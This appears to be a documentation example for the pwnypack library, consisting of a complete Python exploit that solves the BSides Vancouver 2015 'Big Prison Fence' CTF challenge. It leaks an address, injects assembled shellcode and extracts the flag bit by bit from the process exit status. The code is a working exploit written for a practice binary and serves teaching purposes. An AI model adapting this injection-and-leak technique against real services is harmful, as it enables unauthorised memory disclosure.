This example demonstrates how to use *pwnypack* to capture the flag of the Vancouver BSides CTF 2015 'Big Prison Fence' challenge.

```python
#! /usr/bin/env python

from __future__ import print_function

from pwny import *
target.arch = Architecture.x86


def leak_byte(offset):
    v = 0
    for bit in range(8):
        while True:
            f = Flow.execute('./bigpf')
            # f = Flow.connect_tcp('bigprisonfence.termsec.net', 49782)

            f.until(b'NAME PROGRAM\n')
            f.writeline(b'A' * 32)
            line = f.readline().strip()
            if len(line) != 45:
                # address contained a nul byte, retry.
                f.kill()
                continue
            flag_addr = U(line[-4:])

            program = asm('''
                mov   eax,        %d
                mov   ebx,        0
                test  byte [eax], %d
                sete  bl
                mov   eax,        1
                int   0x80
            ''' % (flag_addr + offset, 1 << bit))

            f.until(b'LOAD PROGRAM\n')
            f.write(P32(len(program)) + program, echo=False)

            try:
                f.until(b'THANK YOU\n')
                v |= 1 << bit
            except EOFError:
                pass

            f.close()
            break

    return chr(v)


flag = c = ''
o = len(flag)
while c != '\0':
    flag += c
    c = leak_byte(o)
    o += 1

print('Here is the flag:', flag)
```